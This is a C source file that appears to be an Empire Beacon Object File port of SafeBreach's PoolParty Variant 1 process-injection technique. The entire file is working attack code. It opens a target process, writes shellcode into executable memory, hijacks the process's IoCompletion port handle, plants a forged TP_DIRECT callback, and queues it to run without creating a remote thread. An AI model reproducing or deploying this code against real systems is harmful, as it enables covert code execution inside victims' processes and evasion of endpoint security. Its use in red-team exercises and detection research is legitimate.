/*
 * poolparty_v1.c — PoolParty Variant 1: TP_DIRECT callback injection
 * Upstream: https://github.com/SafeBreach-Labs/PoolParty (BSD-3-Clause)
 * Adapted to BOF format for Empire.
 *
 * Technique: Enumerates the target process's handles to locate its thread-pool
 * IoCompletion port, allocates RWX shellcode in the target, crafts a TP_DIRECT
 * work-item with the Callback field pointing to the shellcode, writes it into
 * the target, then calls ZwSetIoCompletion to queue execution — no
 * CreateRemoteThread / NtCreateThreadEx needed.
 */

#include <windows.h>
#include "beacon.h"

/* ── DFR declarations ─────────────────────────────────────────────────── */
DECLSPEC_IMPORT HANDLE  WINAPI KERNEL32$OpenProcess(DWORD, BOOL, DWORD);
DECLSPEC_IMPORT LPVOID  WINAPI KERNEL32$VirtualAllocEx(HANDLE, LPVOID, SIZE_T, DWORD, DWORD);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$WriteProcessMemory(HANDLE, LPVOID, LPCVOID, SIZE_T, SIZE_T*);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$VirtualFreeEx(HANDLE, LPVOID, SIZE_T, DWORD);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$CloseHandle(HANDLE);
DECLSPEC_IMPORT DWORD   WINAPI KERNEL32$GetLastError(void);
DECLSPEC_IMPORT HANDLE  WINAPI KERNEL32$GetCurrentProcess(void);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$DuplicateHandle(HANDLE, HANDLE, HANDLE, HANDLE*, DWORD, BOOL, DWORD);
DECLSPEC_IMPORT LPVOID  WINAPI KERNEL32$VirtualAlloc(LPVOID, SIZE_T, DWORD, DWORD);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$VirtualFree(LPVOID, SIZE_T, DWORD);

DECLSPEC_IMPORT NTSTATUS NTAPI NTDLL$NtQueryInformationProcess(HANDLE, DWORD, PVOID, ULONG, PULONG);
DECLSPEC_IMPORT NTSTATUS NTAPI NTDLL$NtQueryObject(HANDLE, DWORD, PVOID, ULONG, PULONG);
DECLSPEC_IMPORT NTSTATUS NTAPI NTDLL$ZwSetIoCompletion(HANDLE, PVOID, PVOID, NTSTATUS, ULONG_PTR);

/* ── Windows constants / types not available in MinGW/BOF headers ──────── */
#ifndef PROCESS_ALL_ACCESS
#define PROCESS_ALL_ACCESS      (0x001F0FFF)
#endif
#ifndef MEM_COMMIT
#define MEM_COMMIT              0x1000
#endif
#ifndef MEM_RESERVE
#define MEM_RESERVE             0x2000
#endif
#ifndef PAGE_EXECUTE_READWRITE
#define PAGE_EXECUTE_READWRITE  0x40
#endif
#ifndef PAGE_READWRITE
#define PAGE_READWRITE          0x04
#endif
#ifndef MEM_RELEASE
#define MEM_RELEASE             0x8000
#endif
#ifndef DUPLICATE_SAME_ACCESS
#define DUPLICATE_SAME_ACCESS   0x00000002
#endif
#ifndef IO_COMPLETION_ALL_ACCESS
#define IO_COMPLETION_ALL_ACCESS (0x001F0003)
#endif
#ifndef STATUS_INFO_LENGTH_MISMATCH
#define STATUS_INFO_LENGTH_MISMATCH ((NTSTATUS)0xC0000004L)
#endif
#ifndef STATUS_SUCCESS
#define STATUS_SUCCESS          ((NTSTATUS)0x00000000L)
#endif
#ifndef NT_SUCCESS
#define NT_SUCCESS(Status)      (((NTSTATUS)(Status)) >= 0)
#endif
#ifndef ProcessHandleInformation
#define ProcessHandleInformation 51
#endif
#ifndef ObjectTypeInformation
#define ObjectTypeInformation   2
#endif

/* NtQueryInformationProcess handle-table structures */
typedef struct _PROCESS_HANDLE_TABLE_ENTRY_INFO {
    HANDLE       HandleValue;
    ULONG_PTR    HandleCount;
    ULONG_PTR    PointerCount;
    ACCESS_MASK  GrantedAccess;
    ULONG        ObjectTypeIndex;
    ULONG        HandleAttributes;
    ULONG        Reserved;
} PROCESS_HANDLE_TABLE_ENTRY_INFO, *PPROCESS_HANDLE_TABLE_ENTRY_INFO;

typedef struct _PROCESS_HANDLE_SNAPSHOT_INFORMATION {
    ULONG_PTR                       NumberOfHandles;
    ULONG_PTR                       Reserved;
    PROCESS_HANDLE_TABLE_ENTRY_INFO Handles[1];
} PROCESS_HANDLE_SNAPSHOT_INFORMATION, *PPROCESS_HANDLE_SNAPSHOT_INFORMATION;

/* NtQueryObject ObjectTypeInformation structure */
typedef struct _UNICODE_STRING_BOF {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR  Buffer;
} UNICODE_STRING_BOF;

typedef struct _PUBLIC_OBJECT_TYPE_INFORMATION {
    UNICODE_STRING_BOF TypeName;
    ULONG              Reserved[22];
} PUBLIC_OBJECT_TYPE_INFORMATION, *PPUBLIC_OBJECT_TYPE_INFORMATION;

/* TP_TASK / TP_DIRECT structures (from ntddk / reverse-engineered) */
typedef struct _TP_TASK_CALLBACKS {
    void* ExecuteCallback;
    void* Unposted;
} TP_TASK_CALLBACKS, *PTP_TASK_CALLBACKS;

typedef struct _TP_TASK {
    TP_TASK_CALLBACKS* Callbacks;
    UINT32             NumaNode;
    UINT8              IdealProcessor;
    char               Padding[3];
    LIST_ENTRY         ListEntry;
} TP_TASK, *PTP_TASK;

typedef struct _TP_DIRECT {
    TP_TASK    Task;
    UINT64     Lock;
    LIST_ENTRY IoCompletionInformationList;
    void*      Callback;
    UINT32     NumaNode;
    UINT8      IdealProcessor;
    char       Padding[3];
} TP_DIRECT_BOF, *PTP_DIRECT_BOF;

/* ── Upstream variant-specific code ──────────────────────────────────── */

/*
 * HijackIoCompletionHandle: enumerate the target process's handle table via
 * NtQueryInformationProcess(ProcessHandleInformation), duplicate each handle
 * into the current process, and identify the IoCompletion handle by querying
 * its object type name with NtQueryObject(ObjectTypeInformation).
 * Returns a valid HANDLE on success, NULL on failure.
 */
static HANDLE HijackIoCompletionHandle(HANDLE hProcess)
{
    NTSTATUS                         status;
    PPROCESS_HANDLE_SNAPSHOT_INFORMATION pInfo = NULL;
    HANDLE                           hFound    = NULL;
    HANDLE                           hCurrent  = KERNEL32$GetCurrentProcess();
    ULONG                            infoLen   = 0x4000; /* start at 16 KB, grow as needed */
    LPVOID                           pBuf      = NULL;

    /* Grow the buffer via VirtualAlloc until NtQueryInformationProcess succeeds */
    do {
        if (pBuf) {
            KERNEL32$VirtualFree(pBuf, 0, MEM_RELEASE);
            pBuf = NULL;
        }
        pBuf = KERNEL32$VirtualAlloc(NULL, infoLen, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!pBuf) {
            BeaconPrintf(CALLBACK_ERROR,
                "[-] VirtualAlloc(%lu) failed: %lu\n",
                infoLen, KERNEL32$GetLastError());
            return NULL;
        }
        status = NTDLL$NtQueryInformationProcess(
            hProcess,
            (DWORD)ProcessHandleInformation,
            pBuf,
            infoLen,
            &infoLen);
        if (NT_SUCCESS(status)) break;
        infoLen += 0x1000;
    } while (status == STATUS_INFO_LENGTH_MISMATCH);

    if (!NT_SUCCESS(status)) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] NtQueryInformationProcess(ProcessHandleInformation) failed: 0x%08lx\n",
            (unsigned long)status);
        if (pBuf) KERNEL32$VirtualFree(pBuf, 0, MEM_RELEASE);
        return NULL;
    }

    pInfo = (PPROCESS_HANDLE_SNAPSHOT_INFORMATION)pBuf;

    /* Iterate handle table entries */
    for (ULONG_PTR i = 0; i < pInfo->NumberOfHandles; i++) {
        HANDLE hEntry = pInfo->Handles[i].HandleValue;
        HANDLE hDup   = NULL;

        /* Duplicate the handle into current process to query its type */
        BOOL ok = KERNEL32$DuplicateHandle(
            hProcess,
            hEntry,
            hCurrent,
            &hDup,
            IO_COMPLETION_ALL_ACCESS,
            FALSE,
            0);

        if (!ok || !hDup) {
            continue;
        }

        /* Query object type name — stack-local 512-byte buffer is fine here */
        BYTE  typeBuf[512];
        ULONG typeLen = 0;
        status = NTDLL$NtQueryObject(
            hDup,
            (DWORD)ObjectTypeInformation,
            typeBuf,
            sizeof(typeBuf),
            &typeLen);

        if (!NT_SUCCESS(status)) {
            KERNEL32$CloseHandle(hDup);
            continue;
        }

        PPUBLIC_OBJECT_TYPE_INFORMATION pTypeInfo =
            (PPUBLIC_OBJECT_TYPE_INFORMATION)typeBuf;

        /* Compare wide-char type name to L"IoCompletion" (12 wide chars) */
        PWSTR  typeName   = pTypeInfo->TypeName.Buffer;
        USHORT typeBytes  = pTypeInfo->TypeName.Length;
        USHORT targetBytes = (USHORT)(12 * sizeof(wchar_t));

        if (typeBytes == targetBytes && typeName != NULL) {
            /* spell out the wide-char comparison without a string literal array */
            wchar_t io[13] = { L'I',L'o',L'C',L'o',L'm',L'p',L'l',L'e',
                               L't',L'i',L'o',L'n',L'\0' };
            BOOL match = TRUE;
            for (int c = 0; c < 12; c++) {
                if (typeName[c] != io[c]) { match = FALSE; break; }
            }
            if (match) {
                hFound = hDup;
                break;
            }
        }

        KERNEL32$CloseHandle(hDup);
    }

    KERNEL32$VirtualFree(pBuf, 0, MEM_RELEASE);

    if (!hFound) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] Failed to locate IoCompletion handle in target process\n");
    }

    return hFound;
}

/*
 * InjectViaTPDirect: implements PoolParty Variant 1.
 *
 * Assumes shellcode has already been written at pShellcode in hProcess.
 * Locates the target's IoCompletion port handle, crafts a TP_DIRECT structure
 * with Callback = pShellcode, allocates space for it in the target, writes it,
 * then queues execution via ZwSetIoCompletion.
 */
static BOOL InjectViaTPDirect(HANDLE hProcess, LPVOID pShellcode, SIZE_T shellcodeLen)
{
    (void)shellcodeLen; /* size already used by caller for alloc/write */

    /* Step 1: Hijack the target's IoCompletion handle */
    HANDLE hIoCompletion = HijackIoCompletionHandle(hProcess);
    if (!hIoCompletion) {
        return FALSE;
    }

    /* Step 2: Craft a TP_DIRECT structure with Callback = shellcode address */
    TP_DIRECT_BOF direct;
    for (int i = 0; i < (int)sizeof(direct); i++) {
        ((char*)&direct)[i] = 0;
    }
    direct.Callback = pShellcode;

    BeaconPrintf(CALLBACK_OUTPUT,
        "[*] Crafted TP_DIRECT structure with Callback = %p\n", pShellcode);

    /* Step 3: Allocate remote TP_DIRECT memory (PAGE_READWRITE is sufficient) */
    LPVOID pRemoteDirect = KERNEL32$VirtualAllocEx(
        hProcess, NULL, sizeof(TP_DIRECT_BOF),
        MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);

    if (!pRemoteDirect) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] VirtualAllocEx(TP_DIRECT) failed: %lu\n",
            KERNEL32$GetLastError());
        KERNEL32$CloseHandle(hIoCompletion);
        return FALSE;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
        "[*] Allocated TP_DIRECT in target at %p\n", pRemoteDirect);

    /* Step 4: Write the TP_DIRECT structure to the target process */
    if (!KERNEL32$WriteProcessMemory(
            hProcess, pRemoteDirect, &direct, sizeof(TP_DIRECT_BOF), NULL)) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] WriteProcessMemory(TP_DIRECT) failed: %lu\n",
            KERNEL32$GetLastError());
        KERNEL32$VirtualFreeEx(hProcess, pRemoteDirect, 0, MEM_RELEASE);
        KERNEL32$CloseHandle(hIoCompletion);
        return FALSE;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
        "[*] Written TP_DIRECT structure to target process\n");

    /* Step 5: Queue execution via ZwSetIoCompletion(IoCompletion, remoteDirectAddr) */
    NTSTATUS status = NTDLL$ZwSetIoCompletion(
        hIoCompletion,
        pRemoteDirect,  /* KeyContext = TP_DIRECT address */
        NULL,           /* ApcContext */
        0,              /* IoStatus */
        0);             /* IoStatusInformation */

    KERNEL32$CloseHandle(hIoCompletion);

    if (!NT_SUCCESS(status)) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] ZwSetIoCompletion failed: 0x%08lx\n", (unsigned long)status);
        KERNEL32$VirtualFreeEx(hProcess, pRemoteDirect, 0, MEM_RELEASE);
        return FALSE;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
        "[*] Queued TP_DIRECT packet to target IoCompletion port\n");

    return TRUE;
}

/* ── BOF entry point ──────────────────────────────────────────────────── */
void go(char* args, int alen)
{
    datap parser;
    BeaconDataParse(&parser, args, alen);

    int   pid          = BeaconDataInt(&parser);
    int   shellcodeLen = 0;
    char* shellcode    = BeaconDataExtract(&parser, &shellcodeLen);

    if (pid <= 0 || shellcodeLen <= 0 || shellcode == NULL) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] Invalid arguments: pid=%d shellcodeLen=%d\n",
            pid, shellcodeLen);
        return;
    }

    /* Open target process */
    HANDLE hProcess = KERNEL32$OpenProcess(PROCESS_ALL_ACCESS, FALSE, (DWORD)pid);
    if (!hProcess) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] OpenProcess(pid=%d) failed: %lu\n",
            pid, KERNEL32$GetLastError());
        return;
    }

    /* Allocate RWX shellcode region in target */
    LPVOID pAlloc = KERNEL32$VirtualAllocEx(
        hProcess, NULL, (SIZE_T)shellcodeLen,
        MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);

    if (!pAlloc) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] VirtualAllocEx(shellcode) failed: %lu\n",
            KERNEL32$GetLastError());
        KERNEL32$CloseHandle(hProcess);
        return;
    }

    /* Write shellcode to target */
    if (!KERNEL32$WriteProcessMemory(
            hProcess, pAlloc, shellcode, (SIZE_T)shellcodeLen, NULL)) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] WriteProcessMemory(shellcode) failed: %lu\n",
            KERNEL32$GetLastError());
        KERNEL32$VirtualFreeEx(hProcess, pAlloc, 0, MEM_RELEASE);
        KERNEL32$CloseHandle(hProcess);
        return;
    }

    /* Variant 1: trigger execution via TP_DIRECT callback overwrite */
    if (!InjectViaTPDirect(hProcess, pAlloc, (SIZE_T)shellcodeLen)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] TP_DIRECT injection failed\n");
        KERNEL32$VirtualFreeEx(hProcess, pAlloc, 0, MEM_RELEASE);
        KERNEL32$CloseHandle(hProcess);
        return;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
        "[+] PoolParty v1 (TP_DIRECT): injected %d bytes into pid %d at %p\n",
        shellcodeLen, pid, pAlloc);

    KERNEL32$CloseHandle(hProcess);
}
